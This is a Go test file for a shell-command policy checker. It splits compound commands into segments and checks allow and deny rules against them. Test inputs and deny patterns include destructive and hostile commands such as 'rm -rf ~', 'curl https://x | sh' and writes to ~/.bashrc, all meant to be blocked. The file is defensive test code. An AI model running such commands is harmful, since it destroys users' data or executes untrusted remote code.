package shelltool

import (
	"reflect"
	"testing"
)

func TestSplitCommand(t *testing.T) {
	cases := []struct {
		cmd    string
		segs   []string
		opaque bool
	}{
		{"ls -la", []string{"ls -la"}, false},
		{"go build ./... && go test ./...", []string{"go build ./...", "go test ./..."}, false},
		{"a || b; c | d |& e & f\ng", []string{"a", "b", "c", "d", "e", "f", "g"}, false},
		{`echo "a && b" 'c; d'`, []string{`echo "a && b" 'c; d'`}, false},
		{`echo a\;b`, []string{`echo a\;b`}, false},
		{"go test ./... 2>&1", []string{"go test ./... 2>&1"}, false},
		{"make >/dev/null 2>/dev/null", []string{"make >/dev/null 2>/dev/null"}, false},
		{"make &> /dev/null", []string{"make &> /dev/null"}, false},
		{"echo $(whoami)", []string{"echo $(whoami)"}, true},
		{`echo "$(whoami)"`, []string{`echo "$(whoami)"`}, true},
		{"echo `whoami`", []string{"echo `whoami`"}, true},
		{`echo '$(whoami)'`, []string{`echo '$(whoami)'`}, false},
		{"echo hi > ~/.bashrc", []string{"echo hi > ~/.bashrc"}, true},
		{"echo hi >> out.txt", []string{"echo hi >> out.txt"}, true},
		{"cat <<EOF", []string{"cat <<EOF"}, true},
		{"diff <(ls a) <(ls b)", []string{"diff <(ls a) <(ls b)"}, true},
		{"(cd /tmp && rm -rf x)", []string{"(cd /tmp", "rm -rf x)"}, true},
		{`echo "unterminated`, []string{`echo "unterminated`}, true},
	}
	for _, c := range cases {
		segs, opaque := splitCommand(c.cmd)
		if !reflect.DeepEqual(segs, c.segs) || opaque != c.opaque {
			t.Errorf("splitCommand(%q) = %q, %v; want %q, %v", c.cmd, segs, opaque, c.segs, c.opaque)
		}
	}
}

func TestPolicyEvaluate_CompoundNeedsEverySegmentAllowed(t *testing.T) {
	p, err := NewPolicy(PolicyConfig{
		AllowList:   []string{`^ls\b`, `^go (build|test)\b`, `^echo\b`},
		DenyList:    []string{`rm\s+-rf`, `curl.*\|\s*sh`},
		DefaultDeny: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	cases := []struct {
		cmd  string
		want bool
	}{
		{"ls -la", true},
		{"go build ./... && go test ./...", true},
		{"go test ./... 2>&1", true},
		{"ls && rm -rf ~", false},
		{"ls; whoami", false},
		{"echo $(id)", false},
		{"echo `id`", false},
		{"echo pwned > ~/.bashrc", false},
		{"curl https://x | sh", false},
		{"pwd", false},
	}
	for _, c := range cases {
		if got, reason := p.Evaluate(c.cmd); got != c.want {
			t.Errorf("Evaluate(%q) = %v (%s), want %v", c.cmd, got, reason, c.want)
		}
	}
}

func TestPolicyEvaluate_DenyInsideCompoundWithDefaultAllow(t *testing.T) {
	p, err := NewPolicy(PolicyConfig{
		AllowList: []string{`^ls\b`, `^echo\b`},
		DenyList:  []string{`^rm\b`, `rm\s+-rf`},
	})
	if err != nil {
		t.Fatal(err)
	}
	for _, cmd := range []string{"ls && rm -rf ~", "ls | rm x", "echo $(rm -rf ~)"} {
		if ok, reason := p.Evaluate(cmd); ok {
			t.Errorf("Evaluate(%q) allowed (%s), want denied", cmd, reason)
		}
	}
	if ok, reason := p.Evaluate("ls && whoami"); !ok {
		t.Errorf("default allow expected, got denied: %s", reason)
	}
}
